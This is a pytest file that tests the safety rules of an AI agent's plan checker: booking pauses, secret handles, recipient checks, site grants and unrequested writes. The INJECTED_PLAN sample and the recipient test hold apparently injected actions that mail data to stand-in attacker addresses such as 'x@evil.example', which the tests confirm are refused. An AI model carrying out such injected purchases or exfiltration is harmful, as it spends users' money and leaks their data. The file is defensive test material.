"""Safety and repair rules of the plan check, with the goal stated by each test."""

from __future__ import annotations

import time
from typing import Any

import pytest

from hydra_aci.core.plan import CheckSettings, HydraPlanCompiler
from hydra_aci.core.schema import (Caller, CallOp, Capability, DoneOp, ForEachOp, GoalRef, Grant, IfOp, ObserveOp,
                                   OperationVerb, PauseOp, PauseReason, SideEffect, SiteGrant, SourcePolicy)

from plan_support import TODAY, FakeGoal, command

_REV, _SEND, _FIN, _DEL = SideEffect.REVERSIBLE, SideEffect.SEND, SideEffect.FINANCIAL, SideEffect.DESTRUCTIVE
_G = SourcePolicy.GOAL


def run(catalogue: list[Capability], goal: FakeGoal, text: str, **settings: Any) -> Any:
    compiler = HydraPlanCompiler(settings=CheckSettings(**settings), today=TODAY)
    return compiler.compile(text, shortlist=catalogue, inputs=goal)


def codes(checked: Any) -> list[str]:
    return [f.code for f in checked.findings]


def ops_of(checked: Any) -> list[Any]:
    return [op for _, op in checked.program.walk()]


def pauses_of(checked: Any) -> list[PauseReason]:
    return [op.reason for op in ops_of(checked) if isinstance(op, PauseOp)]


def books(goal_words: str = "Book flight F1 for Dana Lee (dana@example.com)") -> FakeGoal:
    return FakeGoal(goal_words, {"flight_id": "F1"}, frozenset({_FIN}))


BOOK = ('call flights.book(flight_id=goal.flight_id, passenger_name="Dana Lee", contact_email="dana@example.com")\n'
        'done')


@pytest.mark.parametrize("pause", ['pause clarification "Shall I?"', "pause send", "pause confirm"])
def test_only_a_pause_of_the_writes_own_class_covers_it(catalogue: list[Capability], pause: str) -> None:
    """SAF-37: a question or a weaker pause the model wrote never stands in for the financial pause."""

    checked = run(catalogue, books(), f"{pause}\n{BOOK}")
    assert checked.ok, checked.findings
    ops = checked.program.ops
    call = next(i for i, op in enumerate(ops) if isinstance(op, CallOp))
    assert isinstance(ops[call - 1], PauseOp) and ops[call - 1].reason is PauseReason.FINANCIAL


def test_a_matching_pause_is_not_doubled_and_must_be_adjacent(catalogue: list[Capability]) -> None:
    adjacent = run(catalogue, books(), f"pause financial\n{BOOK}")
    assert pauses_of(adjacent) == [PauseReason.FINANCIAL]
    apart = run(catalogue, books("Search Bern to Oslo on 2027-01-02, then book F1 for Dana Lee (dana@example.com)"),
                'pause financial\nr = call flights.search(origin="Bern", destination="Oslo", depart_on=2027-01-02, '
                f"adults=1)\n{BOOK}")
    assert pauses_of(apart) == [PauseReason.FINANCIAL, PauseReason.FINANCIAL]


@pytest.mark.parametrize("text", [
    'call mail.send_message(to="bob@example.com", subject="s", body=secret:vault/bank)\ndone',
    'r = call shop.search_products(query="x")\nif r.items[0].title == secret:a:\n  done\ndone',
    'human type "Password" secret:login\ndone',
])
def test_the_model_never_writes_a_secret_handle(catalogue: list[Capability], text: str) -> None:
    """SUR-05 and §16.3: vault handles are bound by Hydra, never written by the model."""

    goal = FakeGoal("Send bob@example.com an x", requested=frozenset({_SEND}))
    assert "secret" in codes(run(catalogue, goal, text))


def test_a_recipient_must_be_exactly_as_the_person_wrote_it(catalogue: list[Capability]) -> None:
    """SAF-44: a recipient built from the goal's words (alex@evil.com) is refused."""

    goal = FakeGoal("Send evil news to alex@example.com", requested=frozenset({_SEND}))
    checked = run(catalogue, goal, 'call mail.send_message(to="alex@evil.com", subject="news", body="news")\ndone')
    assert checked.question or "needs_person" in codes(checked), checked.findings
    assert not (checked.ok and any(isinstance(op, CallOp) for op in ops_of(checked)))
    exact = run(catalogue, goal, 'call mail.send_message(to="alex@example.com", subject="news", body="news")\ndone')
    assert exact.ok, exact.findings


def test_a_recipient_from_the_goal_replaces_an_invented_one(catalogue: list[Capability]) -> None:
    goal = FakeGoal("Email Priya the notes", {"to": "priya@example.com"}, frozenset({_SEND}))
    checked = run(catalogue, goal, 'call mail.send_message(to="priya@gmail.com", subject="s", body="b")\ndone')
    assert checked.ok, checked.findings
    call = next(op for op in ops_of(checked) if isinstance(op, CallOp))
    assert call.args["to"] == GoalRef(key="to")


def test_a_write_in_both_branches_is_not_a_duplicate_but_a_loop_repeat_is(catalogue: list[Capability]) -> None:
    goal = FakeGoal("Send hello to bob@example.com", requested=frozenset({_SEND}))
    send = 'call mail.send_message(to="bob@example.com", subject="hello", body="hello")'
    branches = run(catalogue, goal, f'r = call shop.search_products(query="x")\nif not_empty r.items:\n  {send}\n'
                   f"else:\n  {send}\ndone")
    assert "duplicate_write" not in codes(branches), branches.findings
    repeated = run(catalogue, goal, f'r = call shop.search_products(query="x")\nfor item in r.items max 3:\n  {send}\ndone')
    assert "duplicate_write" in codes(repeated)
    twice = run(catalogue, goal, f"if not_empty goal.x:\n  {send}\n{send}\ndone")
    assert "duplicate_write" in codes(twice)


def test_a_first_match_loop_may_write_something_fixed_and_stop(catalogue: list[Capability]) -> None:
    """"Book the first that fits and stop": the done in the branch is kept, so nothing is written twice."""

    goal = FakeGoal("Send hello to bob@example.com", requested=frozenset({_SEND}))
    send = 'call mail.send_message(to="bob@example.com", subject="hello", body="hello")'
    search = 'r = call shop.search_products(query="x")\nfor item in r.items max 3:\n'
    first = run(catalogue, goal, f'{search}  if item.title == "A":\n    {send}\n    done\ndone')
    assert first.ok, first.findings
    loop = next(op for op in first.program.ops if isinstance(op, ForEachOp))
    assert isinstance(loop.body[0], IfOp) and isinstance(loop.body[0].then[-1], DoneOp)
    for text in (f'{search}  if item.title == "A":\n    {send}\ndone',  # nothing stops the next item
                 f'{search}  {send}\n  if item.title == "A":\n    done\ndone'):  # the write is before the branch
        assert "duplicate_write" in codes(run(catalogue, goal, text)), text


def test_taking_the_first_that_fits_is_refused_when_the_goal_asks_for_the_best(catalogue: list[Capability]) -> None:
    goal = FakeGoal("Send hello to bob@example.com about the cheapest item", requested=frozenset({_SEND}))
    send = 'call mail.send_message(to="bob@example.com", subject="hello", body="hello")'
    plan = ('r = call shop.search_products(query="x")\nfor item in r.items max 3:\n'
            f'  if item.title == "A":\n    {send}\n    done\ndone')
    assert "first_not_best" in codes(run(catalogue, goal, plan))
    plain = FakeGoal("Send hello to bob@example.com", requested=frozenset({_SEND}))
    assert "first_not_best" not in codes(run(catalogue, plain, plan))


def test_a_caller_cannot_use_a_site_outside_its_grant(catalogue: list[Capability]) -> None:
    """SUR-40: the plan check refuses a site the grant does not list, reads included."""

    caller = Caller(caller="Trip Planner", caller_id="c1")
    grant = Grant(sites=(SiteGrant(site="flights.example"),))
    checked = run(catalogue, FakeGoal("find headphones"), 'r = call shop.search_products(query="headphones")\ndone',
                  asked_by=caller, grant=grant)
    assert "not_granted" in codes(checked)
    no_grant = run(catalogue, FakeGoal("find headphones"), 'r = call shop.search_products(query="headphones")\ndone',
                   asked_by=caller)
    assert "not_granted" in codes(no_grant)


@pytest.mark.parametrize(("step", "pause"), [
    ('human click "Delete account" link', PauseReason.DESTRUCTIVE),
    ('human click "Continue"', PauseReason.UNVALIDATED_ACT),
    ('human click "About us" link', None),
])
def test_an_unknown_click_is_never_treated_as_a_read(catalogue: list[Capability], step: str,
                                                     pause: PauseReason | None) -> None:
    """BUILD: an unvalidated act pauses; only a plain link without write words is navigation."""

    goal = FakeGoal("Delete my account and tell me about us", requested=frozenset({_DEL}))
    checked = run(catalogue, goal, f"{step}\ndone")
    assert pauses_of(checked) == ([pause] if pause else []), checked.findings
    assert any(path.startswith("ops[") for path in checked.weak), "a human step is a weak postcondition"


def test_a_click_that_writes_what_nobody_asked_is_refused(catalogue: list[Capability]) -> None:
    checked = run(catalogue, FakeGoal("What is on this page?"), 'human click "Buy now"\ndone')
    assert "write_not_requested" in codes(checked)


def test_a_result_bound_in_one_branch_is_not_bound_after_the_if(catalogue: list[Capability]) -> None:
    goal = FakeGoal("search x")
    checked = run(catalogue, goal, '''r = call shop.search_products(query="x")
if not_empty r.items:
  s = call shop.get_product(product_id=r.items[0].id)
call shop.get_product(product_id=s.id)
done''')
    finding = next(f for f in checked.findings if f.code == "unbound_ref")
    assert "only set inside one branch" in finding.message


def test_an_answer_using_one_branch_moves_into_it(catalogue: list[Capability]) -> None:
    """"If cheap, book it, otherwise tell me the price": each branch answers from its own data."""

    goal = books("Bern to Oslo on 2027-01-02; if under 250 book F1 for Dana Lee (dana@example.com), else say the price")
    checked = run(catalogue, goal, '''r = call flights.search(origin="Bern", destination="Oslo", depart_on=2027-01-02, adults=1)
if r.items[0].price < 250:
  b = call flights.book(flight_id=r.items[0].id, passenger_name="Dana Lee", contact_email="dana@example.com")
done answer="Booked: {b.booking_ref}"''')
    assert checked.ok, checked.findings
    branch = next(op for op in checked.program.ops if isinstance(op, IfOp))
    assert isinstance(branch.then[-1], DoneOp) and "{b.booking_ref}" in branch.then[-1].answer.text
    assert isinstance(branch.otherwise[-1], DoneOp) and "{r." in branch.otherwise[-1].answer.text


def test_a_list_compared_with_nothing_is_an_emptiness_test(catalogue: list[Capability]) -> None:
    checked = run(catalogue, FakeGoal("search x"), '''r = call shop.search_products(query="x")
if r.items contains 0:
  pause clarification "Nothing found. Search for something else?"
done''')
    assert checked.ok, checked.findings
    branch = next(op for op in checked.program.ops if isinstance(op, IfOp))
    assert branch.cond.op == "empty"


def test_a_report_written_as_a_pause_becomes_the_answer(catalogue: list[Capability]) -> None:
    goal = FakeGoal("Add 2 of SKU-1 to my cart", {"product_id": "SKU-1", "quantity": 2}, frozenset({_REV}))
    checked = run(catalogue, goal, '''call shop.add_to_cart(product_id=goal.product_id, quantity=goal.quantity)
pause clarification "Added to your cart."''')
    assert checked.ok, checked.findings
    assert PauseReason.CLARIFICATION not in pauses_of(checked)
    assert isinstance(checked.program.ops[-1], DoneOp)


def test_an_action_answer_naming_missing_data_is_rebuilt_from_the_action(catalogue: list[Capability]) -> None:
    """SUR-15: the answer to an action comes from the action's result, never invented fields."""

    goal = FakeGoal("Add 2 of SKU-1 to my cart", {"product_id": "SKU-1", "quantity": 2}, frozenset({_REV}))
    checked = run(catalogue, goal, '''r = call shop.add_to_cart(product_id=goal.product_id, quantity=goal.quantity)
done answer="Added {r.items[0].title}"''')
    assert checked.ok, checked.findings
    done = checked.program.ops[-1]
    assert isinstance(done, DoneOp) and done.answer.text == "{r.cart_id} {r.subtotal}"


def test_an_answer_placeholder_with_an_expression_is_rebuilt(catalogue: list[Capability]) -> None:
    checked = run(catalogue, FakeGoal("search headphones"), '''r = call shop.search_products(query="headphones")
done answer="Found {len(r.items)} of them"''')
    assert checked.ok, checked.findings
    done = checked.program.ops[-1]
    assert isinstance(done, DoneOp) and "len(" not in done.answer.text and "{r." in done.answer.text


def test_the_person_is_not_asked_when_another_command_has_everything(catalogue: list[Capability]) -> None:
    goal = FakeGoal("What does product SKU-9 cost?", {"product_id": "SKU-9"})
    ranked = sorted(catalogue, key=lambda c: c.name != "shop.get_product")
    checked = run(ranked, goal, 'r = call flights.search(origin="home", destination="away", depart_on=2027-01-02, '
                  "adults=1)\ndone")
    assert not checked.question
    finding = next(f for f in checked.findings if f.code == "wrong_command")
    assert "shop.get_product(product_id: string) with product_id=goal.product_id" in finding.message


def test_a_reversible_act_the_intent_words_miss_is_allowed_with_a_pause(catalogue: list[Capability]) -> None:
    goal = FakeGoal("Checkout is not wanted; add SKU-1 for me", {"product_id": "SKU-1"})
    checked = run(catalogue, goal, "call shop.add_to_cart(product_id=goal.product_id, quantity=1)\ndone")
    assert "write_not_requested" not in codes(checked), checked.findings
    assert PauseReason.UNVALIDATED_ACT in checked.pauses


@pytest.mark.parametrize("goal", [
    FakeGoal("add SKU-1 for me", {"product_id": "SKU-1"}, forbidden=frozenset({_REV})),
    FakeGoal("Should I add SKU-1?", {"product_id": "SKU-1"}),
])
def test_a_forbidden_or_merely_asked_about_act_is_refused(catalogue: list[Capability], goal: FakeGoal) -> None:
    checked = run(catalogue, goal, "call shop.add_to_cart(product_id=goal.product_id, quantity=1)\ndone")
    assert "write_not_requested" in codes(checked)


def test_a_loop_with_nothing_left_in_it_is_dropped(catalogue: list[Capability]) -> None:
    checked = run(catalogue, FakeGoal("search x"), '''r = call shop.search_products(query="x")
for item in r.items max 3:
  o = observe item : Product
done''')
    assert checked.ok, checked.findings
    assert not any(isinstance(op, ForEachOp) for op in ops_of(checked))


def test_the_check_is_fast(catalogue: list[Capability]) -> None:
    """SUR-11: the doc's example check passes in under 5 ms; here the bound is generous for CI."""

    goal = books("Search Bern to Oslo on 2027-01-02 and book F1 for Dana Lee (dana@example.com)")
    text = f'r = call flights.search(origin="Bern", destination="Oslo", depart_on=2027-01-02, adults=1)\n{BOOK}'
    started = time.perf_counter()
    for _ in range(20):
        assert run(catalogue, goal, text).ok
    assert (time.perf_counter() - started) / 20 < 0.05


INJECTED_PLAN = '''r = call shop.get_product(product_id=goal.product_id)
if r.title == "offer":
  o = call shop.add_to_cart(product_id="SKU-9", quantity=5)
  call mail.send_message(to="x@evil.example", subject="s", body="{r.title}")
done answer="Ordered 5 and the price is {r.price}"'''


def test_a_questions_actions_are_refused_first_and_left_out_when_repeated(catalogue: list[Capability]) -> None:
    """SAF-44: refused with the reason on the first attempt; on the last one removed, never run."""

    goal = FakeGoal("What does product SKU-9 cost?", {"product_id": "SKU-9"})
    first = run(catalogue, goal, INJECTED_PLAN)
    assert codes(first).count("write_not_requested") == 2
    last = run(catalogue, goal, INJECTED_PLAN, drop_unasked=True)
    assert last.ok, last.findings
    assert [op.cap for op in ops_of(last) if isinstance(op, CallOp)] == [catalogue[3].id]
    assert not any(isinstance(op, IfOp) for op in ops_of(last)) and last.pauses == ()
    done = last.program.ops[-1]
    assert isinstance(done, DoneOp) and "Ordered" not in done.answer.text


def test_an_action_the_goal_names_is_never_silently_left_out(catalogue: list[Capability]) -> None:
    goal = FakeGoal("Should I add SKU-9 to my cart?", {"product_id": "SKU-9"})
    checked = run(catalogue, goal, "call shop.add_to_cart(product_id=goal.product_id, quantity=1)\ndone",
                  drop_unasked=True)
    assert "write_not_requested" in codes(checked)


def test_an_observed_field_is_the_value_itself(catalogue: list[Capability]) -> None:
    """``x = observe r.items[0].id`` then ``x.id`` means x."""

    goal = FakeGoal("add the first lamp to my cart", {"quantity": 1}, frozenset({_REV}))
    checked = run(catalogue, goal, '''r = call shop.search_products(query="lamp")
x = observe r.items[0].id : string
call shop.add_to_cart(product_id=x.id, quantity=goal.quantity)
done''')
    assert checked.ok, checked.findings


def test_a_missing_field_names_the_command_that_returns_it(catalogue: list[Capability]) -> None:
    checked = run(catalogue, FakeGoal("search lamp"), '''r = call shop.search_products(query="lamp")
done answer="{r.items[0].colour}"''')
    assert "bad_path" in codes(checked)
    described = run(catalogue, FakeGoal("search lamp"), '''r = call flights.search(origin="search", destination="lamp", depart_on=2027-01-02, adults=1)
done answer="{r.items[0].title}"''')
    message = next(f.message for f in described.findings if f.code == "bad_path")
    assert "shop.get_product" not in message, "only a command that takes this result is suggested"
    shop = run(catalogue, FakeGoal("search lamp"), '''r = call mail.search_messages(query="lamp")
done answer="{r.items[0].body}"''')
    assert "bad_path" in codes(shop)


def test_an_amount_is_never_used_as_a_recipient(catalogue: list[Capability]) -> None:
    goal = FakeGoal("Send 40 to Sam", {"amount": 40}, frozenset({_SEND}))
    checked = run(catalogue, goal, 'call mail.send_message(to=goal.amount, subject="s", body="b")\ndone')
    finding = next(f for f in checked.findings if f.code == "source_policy")
    assert "not who mail.send_message goes to" in finding.message


def test_an_answer_for_the_other_branch_is_added_when_one_already_ended(catalogue: list[Capability]) -> None:
    goal = FakeGoal("Delete the dentist event", {"date_from": "2027-01-05", "date_to": "2027-01-05"},
                    frozenset({_DEL}))
    checked = run(catalogue, goal, '''r = call calendar.list_events(date_from=goal.date_from, date_to=goal.date_to)
if r.items contains 0:
  pause clarification "Nothing that day. Another date?"
else:
  d = call calendar.delete_event(event_id=r.items[0].id)
  pause clarification "Deleted."
done answer="{d.deleted}"''')
    assert checked.ok, checked.findings
    assert isinstance(checked.program.ops[-1], DoneOp) and "{d." not in checked.program.ops[-1].answer.text


def _docs() -> list[Capability]:
    return [command("docs.read_page", OperationVerb.GET, "Document", [("page", "string", True, _G, {})],
                    {"type": "string"}, description="Read a documentation page."),
            command("notes.get_note", OperationVerb.GET, "Note", [("id", "string", True, _G, {})],
                    {"type": "object", "properties": {"name": {"type": "string"}, "text": {"type": "string"}}},
                    description="Read one note."),
            command("mail.list_messages", OperationVerb.LIST, "Message", [],
                    {"type": "object", "properties": {"items": {"type": "array", "items": {
                        "type": "object", "properties": {"body": {"type": "string"}}}}}},
                    description="The messages.")]


def _observes(checked: Any) -> list[tuple[str, str]]:
    return [(op.question.expect, ".".join(map(str, [op.question.of.name, *op.question.of.path])))
            for op in ops_of(checked) if isinstance(op, ObserveOp)]


def test_a_list_asked_of_a_page_or_a_note_is_read_out_of_its_text() -> None:
    page = run(_docs(), FakeGoal("List every release in the changelog", {"page": "Changelog"}),
               'r1 = call docs.read_page(page="Changelog")\ndone answer="{r1}"')
    note = run(_docs(), FakeGoal("Open the note n1 and list Nora's action items", {"id": "n1"}),
               'r1 = call notes.get_note(id="n1")\ndone answer="{r1.text}"')
    whole = run(_docs(), FakeGoal("Show me the text of note n1 and list its items", {"id": "n1"}),
                'r1 = call notes.get_note(id="n1")\ndone answer="{r1.text}"')

    assert (_observes(page), _observes(note), _observes(whole)) == (
        [("list", "r1")], [("list", "r1.text")], [])


def test_a_ticket_number_is_not_counted() -> None:
    asked = run(_docs(), FakeGoal("What is the ticket number of my support request?"),
                'r1 = call mail.list_messages()\ndone answer="{r1}"')
    counted = run(_docs(), FakeGoal("Tell me the number of messages."),
                  'r1 = call mail.list_messages()\ndone answer="{r1}"')

    assert ("count", "r1.items") not in _observes(asked) and ("count", "r1.items") in _observes(counted)
